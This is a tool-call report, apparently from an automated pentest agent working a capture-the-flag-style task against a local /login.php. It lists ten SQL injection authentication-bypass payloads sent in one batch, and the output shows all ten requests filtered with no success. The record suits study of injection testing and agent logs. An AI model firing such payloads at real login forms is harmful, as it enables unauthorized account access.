# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Call ID**: 3EOnDFEFJolGT95DQjCybZGzL9X

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
body: |-
    username=admin' OR '1'='1'#&password=x
    username=admin'--&password=x
    username=' OR 1=1#&password=x
    username=admin' OR 1=1-- &password=x
    username=" OR "1"="1"&password=x
    username=admin&password=' OR '1'='1
    username=admin&password=' OR 1=1#
    username=admin' AND 1=1-- &password=x
    username=admin' AND 1=2-- &password=x
    username=admin' UNION SELECT 1,2,3-- &password=x
concurrent: 5
content-type: application/x-www-form-urlencoded
delay-seconds: 0
exclude-size: 536-536
https: auto
keyword: flag
max-body-size: 4096
method: POST
paths: |-
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
redirect-times: 3
regexp-match: (?i)(flag|welcome|success|dashboard)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] === Batch Request Summary ===
[info] Total: 10, Success: 0, Filtered: 10, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1880382627.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 0
Filtered: 10
Errors: 0


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
